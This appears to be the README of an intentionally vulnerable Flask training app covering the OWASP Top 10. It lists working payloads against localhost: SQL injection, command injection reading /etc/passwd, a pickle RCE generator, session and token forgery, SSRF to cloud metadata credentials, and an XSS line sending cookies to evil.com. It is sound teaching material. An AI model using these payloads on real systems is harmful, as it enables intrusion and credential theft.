# 🔴 HackShop — OWASP Top 10 Learning Lab

> An intentionally vulnerable e-commerce web app that teaches web security by letting you **actually exploit it** — with real-time explanations of what broke and why.

![Python](https://img.shields.io/badge/Python-3.8+-blue)
![Flask](https://img.shields.io/badge/Flask-2.3.3-green)
![OWASP](https://img.shields.io/badge/OWASP-Top%2010-red)
![License](https://img.shields.io/badge/License-MIT-yellow)
![Educational](https://img.shields.io/badge/Purpose-Educational%20Only-orange)

---

## ⚠️ WARNING

**This application is INTENTIONALLY INSECURE.**

- ❌ Never deploy to a public server or the internet
- ❌ Never run on a shared or production network
- ✅ Only run on `localhost` or an isolated lab environment
- ✅ For educational and security research purposes only

---

## 📸 What Is This?

HackShop is a fake e-commerce store with **every OWASP Top 10 vulnerability deliberately built in**. Unlike just reading about security flaws, you can:

- 💉 Actually run SQL injection payloads that work
- 🔓 Actually bypass authentication and access admin panels
- 🌍 Actually exploit SSRF to read internal server config
- 💀 Actually trigger insecure deserialization for RCE

Each vulnerability has a dedicated learning module with:

| Step | What Happens |
|------|-------------|
| 🧠 **Explain** | Plain English — what the vulnerability is and why it exists |
| 🧪 **Try** | Exact payloads and steps provided |
| 💥 **Break** | Live exploitation against the running app |
| 🔬 **Understand** | Root cause analysis with the vulnerable code shown |
| 🛡️ **Fix** | Secure code replacement shown side-by-side |

---

## 🚀 Quick Setup

### Prerequisites

- Python 3.8 or higher
- pip

### Installation

```bash
# 1. Clone the repository
git clone https://github.com/YOUR_USERNAME/hackshop.git
cd hackshop

# 2. (Optional but recommended) Create a virtual environment
python3 -m venv venv
source venv/bin/activate        # Mac/Linux
venv\Scripts\activate           # Windows

# 3. Install dependencies
pip install flask requests

# 4. Run the app
python3 app.py
```

### Open in Browser

```
http://localhost:5001
```

> If port 5001 is taken, change the port at the bottom of `app.py`:
> `app.run(debug=True, host='0.0.0.0', port=5001)`

---

## 👤 Test Accounts

| Username | Password | Role |
|----------|----------|------|
| `admin` | `admin123` | Admin |
| `alice` | `alice123` | User |
| `bob` | `bob123` | User |

---

## 🗂️ Project Structure

```
hackshop/
├── app.py                        # Main Flask app — all vulnerable routes
├── requirements.txt              # Dependencies
├── README.md
└── app/
    ├── vuln_routes.py            # Blueprint for /vuln/* learning modules
    ├── uploads/                  # Upload directory (intentionally unsecured)
    └── templates/
        ├── base.html             # Shared layout + sidebar
        ├── index.html            # Landing page
        ├── login.html            # SQL injection demo
        ├── register.html
        ├── dashboard.html
        ├── admin.html            # Broken access control demo
        ├── profile.html          # IDOR demo
        ├── search.html           # SQL injection demo
        ├── ping.html             # Command injection demo
        ├── product.html          # XSS demo
        ├── ssrf.html             # SSRF demo
        ├── upload.html           # Unrestricted upload demo
        ├── forgot_password.html  # Insecure design demo
        ├── components.html       # Vulnerable components demo
        ├── deserialization.html  # Pickle RCE demo
        └── vulns/
            ├── a01.html          # Broken Access Control
            ├── a02.html          # Cryptographic Failures
            ├── a03.html          # Injection
            ├── a04.html          # Insecure Design
            ├── a05.html          # Security Misconfiguration
            ├── a06.html          # Vulnerable Components
            ├── a07.html          # Auth Failures
            ├── a08.html          # Software Integrity Failures
            ├── a09.html          # Logging Failures
            ├── a10.html          # SSRF
            └── xss.html          # Cross-Site Scripting
```

---

## 💥 Vulnerability Guide & Attack Cheat Sheet

### A01 — Broken Access Control
**URLs:** `/admin`, `/user/<id>`

| Attack | Steps |
|--------|-------|
| Admin panel bypass | Login as `alice`, visit `/admin` — no role check! |
| IDOR | Visit `/user/1`, `/user/2`, `/user/3` — see any user's credit card + SSN |

```bash
# IDOR — access admin's profile as alice
curl http://localhost:5001/user/1

# Admin panel — no role check
curl -b "session=<alice_session>" http://localhost:5001/admin
```

---

### A02 — Cryptographic Failures
**URLs:** `/api/users`

| Attack | Steps |
|--------|-------|
| Dump password hashes | Visit `/api/users` — all MD5 hashes exposed |
| Crack MD5 | Copy hash → paste at [crackstation.net](https://crackstation.net) |

```bash
# Dump all users including credit cards and SSNs
curl http://localhost:5001/api/users

# MD5 is trivially reversible for common passwords:
# 0192023a7bbd73250516f069df18b500 → alice123
# 0f359740bd1cda994f8b55a == admin123
```

---

### A03 — Injection (SQL + Command)
**URLs:** `/login`, `/search`, `/ping`

| Attack | Payload | Effect |
|--------|---------|--------|
| Login bypass | Username: `admin'--` | Logs in as admin, no password |
| Dump users via search | `%' UNION SELECT id,username,password,description FROM users--` | Returns all credentials |
| List all tables | `%' AND 1=2 UNION SELECT 1,name,sql,4 FROM sqlite_master--` | Shows DB schema |
| Command injection | Hostname: `google.com; whoami` | Runs OS command on server |
| RCE via ping | `google.com; cat /etc/passwd` | Reads server files |

```bash
# SQL Injection login bypass
curl -X POST http://localhost:5001/login \
  -d "username=admin'--&password=anything"

# Command injection via ping tool
curl -X POST http://localhost:5001/ping \
  -d "host=google.com; id"

# UNION inject to dump users
curl "http://localhost:5001/search?q=%25%27%20UNION%20SELECT%20id%2Cusername%2Cpassword%2Cdescription%20FROM%20users--"
```

---

### A04 — Insecure Design
**URL:** `/forgot-password`

| Attack | Steps |
|--------|-------|
| Password hash leak | Enter any username → server returns MD5 hash |
| Brute force login | No rate limiting — guess unlimited passwords |

```bash
# Get alice's password hash directly
curl -X POST http://localhost:5001/forgot-password \
  -d "username=alice"
# Returns: "Your hash is 0192023a7bbd73250516f069df18b500"
# Crack at crackstation.net → alice123
```

---

### A05 — Security Misconfiguration
**URL:** `/config`

| Attack | Steps |
|--------|-------|
| Dump secret key | Visit `/config` — Flask SECRET_KEY exposed |
| Forge session cookie | Use secret key + flask-unsign to become any user |

```bash
# Dump full server config
curl http://localhost:5001/config

# With the secret key, forge a session cookie:
pip install flask-unsign
flask-unsign --sign --cookie "{'user': {'username': 'admin', 'role': 'admin'}}" \
  --secret 'supersecretkey123'
```

---

### A06 — Vulnerable & Outdated Components
**URL:** `/components`

| Library | Version | CVE | Severity |
|---------|---------|-----|----------|
| Flask | 1.0.2 | CVE-2018-1000656 | HIGH |
| Jinja2 | 2.10 | CVE-2019-10906 | MEDIUM |
| Werkzeug | 0.14.1 | CVE-2019-14806 | HIGH |
| PyYAML | 3.13 | CVE-2017-18342 | CRITICAL |
| Pillow | 5.4.1 | CVE-2019-16865 | HIGH |
| requests | 2.18.4 | CVE-2018-18074 | MEDIUM |

```bash
# Scan your own projects
pip install pip-audit
pip-audit
```

---

### A07 — Authentication & Session Failures
**URLs:** `/api/token`, `/api/admin-action`

| Attack | Steps |
|--------|-------|
| Token forgery | Get token → decode Base64 → modify → re-encode → profit |

```bash
# Step 1: Get a token
curl "http://localhost:5001/api/token?username=alice"
# Returns: {"token": "YWxpY2U6YWRtaW46dHJ1ZQ=="}

# Step 2: Decode it
echo "YWxpY2U6YWRtaW46dHJ1ZQ==" | base64 -d
# Output: alice:admin:true  ← it's just plaintext!

# Step 3: Forge a token for "hacker" as admin
echo -n "hacker:admin:true" | base64
# Output: aGFja2VyOmFkbWluOnRydWU=

# Step 4: Use forged token
curl "http://localhost:5001/api/admin-action?token=aGFja2VyOmFkbWluOnRydWU="
# Returns: {"status": "success", "message": "Admin action performed!"}
```

---

### A08 — Software & Data Integrity Failures (Pickle RCE)
**URL:** `/load-prefs`

| Attack | Steps |
|--------|-------|
| Insecure deserialization | Craft malicious pickle payload → send to server → RCE |

```bash
# Generate a safe payload (test deserialization works)
python3 -c "
import pickle, base64
safe = {'theme': 'dark', 'lang': 'en'}
print(base64.b64encode(pickle.dumps(safe)).decode())
"

# Generate a MALICIOUS payload (runs id on server)
python3 -c "
import pickle, base64, os
class Exploit(object):
    def __reduce__(self):
        return (os.system, ('id',))
print(base64.b64encode(pickle.dumps(Exploit())).decode())
"

# Send to server
curl -X POST http://localhost:5001/load-prefs \
  -d "prefs=<BASE64_PAYLOAD_HERE>"
```

---

### A09 — Security Logging & Monitoring Failures
**URL:** `/api/transfer`

| Attack | Steps |
|--------|-------|
| Unlogged transfer | POST to `/api/transfer` — zero audit trail |

```bash
# Transfer money with no log, no auth, no limit
curl -X POST http://localhost:5001/api/transfer \
  -d "amount=99999&to=attacker"

# Repeat 1000 times — no rate limit, no alert, no log
for i in $(seq 1 10); do
  curl -X POST http://localhost:5001/api/transfer \
    -d "amount=1000&to=attacker"
done
```

---

### A10 — Server-Side Request Forgery (SSRF)
**URL:** `/fetch`

| Attack | Payload | Effect |
|--------|---------|--------|
| Read internal config | `http://localhost/config` | Server reads its own config |
| Dump users internally | `http://127.0.0.1:5001/api/users` | Internal API access |
| Cloud metadata | `http://169.254.169.254/latest/meta-data/` | AWS IAM credentials |

```bash
# SSRF — make server fetch its own config
curl -X POST http://localhost:5001/fetch \
  -d "url=http://localhost:5001/config"

# SSRF — access cloud metadata (works in AWS)
curl -X POST http://localhost:5001/fetch \
  -d "url=http://169.254.169.254/latest/meta-data/iam/security-credentials/"
```

---

### Bonus — Cross-Site Scripting (XSS)
**URL:** `/product/1`

| Attack | Payload | Effect |
|--------|---------|--------|
| Alert box | `<script>alert('XSS')</script>` | Proves execution |
| Cookie theft | `<script>fetch('https://evil.com/?c='+btoa(document.cookie))</script>` | Steals session |
| Defacement | `<img src=x onerror="document.body.innerHTML='HACKED'">` | Page takeover |

```bash
# Post XSS payload as a comment
curl -X POST http://localhost:5001/comment \
  -d "product_id=1&comment=<script>alert('XSS')</script>"

# Then visit /product/1 — script executes in browser
```

---

## 🛡️ Learning Path (Recommended Order)

```
1. A03 Injection          ← Most satisfying, easiest to see work
2. A01 Broken Access      ← Immediately intuitive
3. A02 Crypto Failures    ← See real data leak
4. A10 SSRF               ← Mind-bending concept
5. A07 Auth Failures      ← Token forgery is fun
6. A05 Misconfiguration   ← Shockingly common in real life
7. A08 Deserialization    ← Advanced but powerful
8. A04 Insecure Design    ← Conceptual, important
9. A09 Logging Failures   ← Often overlooked
10. A06 Components        ← Good DevOps awareness
Bonus: XSS               ← Classic, still devastating
```

---

## 🔧 Troubleshooting

**Port already in use:**
```bash
# Change port in app.py last line:
app.run(debug=True, host='0.0.0.0', port=5002)
# On Mac, disable AirPlay Receiver in System Settings
```

**ModuleNotFoundError:**
```bash
# Make sure you're in the hackshop/ root directory
cd hackshop
python3 app.py
```

**Templates not found:**
```bash
# Verify structure
ls app/templates/vulns/
# Should show: a01.html a02.html ... xss.html
```

**Reset the database:**
```bash
rm owasp.db
python3 app.py   # Recreates with fresh seed data
```

---

## 🤝 Contributing

Contributions are welcome! Ideas for improvement:

- 🐳 Add Docker support for one-command setup
- 🏁 Add CTF-style flags hidden inside each vulnerability
- 📊 Add a progress tracker that marks vulns as completed
- 🔄 Add a "secure mode" toggle that patches each vulnerability
- 🆕 Add more vulnerabilities (XXE, SSTI, Path Traversal)
- 🌍 Translate learning modules to other languages

### How to contribute:
```bash
git fork https://github.com/YOUR_USERNAME/hackshop
git checkout -b feature/my-improvement
# Make your changes
git commit -m "Add: description of change"
git push origin feature/my-improvement
# Open a Pull Request
```

---

## 📚 Further Learning

| Resource | Description |
|----------|-------------|
| [OWASP Top 10](https://owasp.org/www-project-top-ten/) | Official OWASP documentation |
| [OWASP WebGoat](https://github.com/WebGoat/WebGoat) | Another vulnerable app to practice on |
| [HackTheBox](https://hackthebox.com) | Real-world CTF challenges |
| [PortSwigger Web Academy](https://portswigger.net/web-security) | Free, excellent web security labs |
| [TryHackMe](https://tryhackme.com) | Beginner-friendly guided hacking |
| [Burp Suite](https://portswigger.net/burp) | Essential web security testing tool |

---

## 📄 License

MIT License — free to use, modify, and share for educational purposes.

---

<div align="center">

**Built for learning. Break responsibly. Fix everything.**

⭐ Star this repo if it helped you learn something!

</div>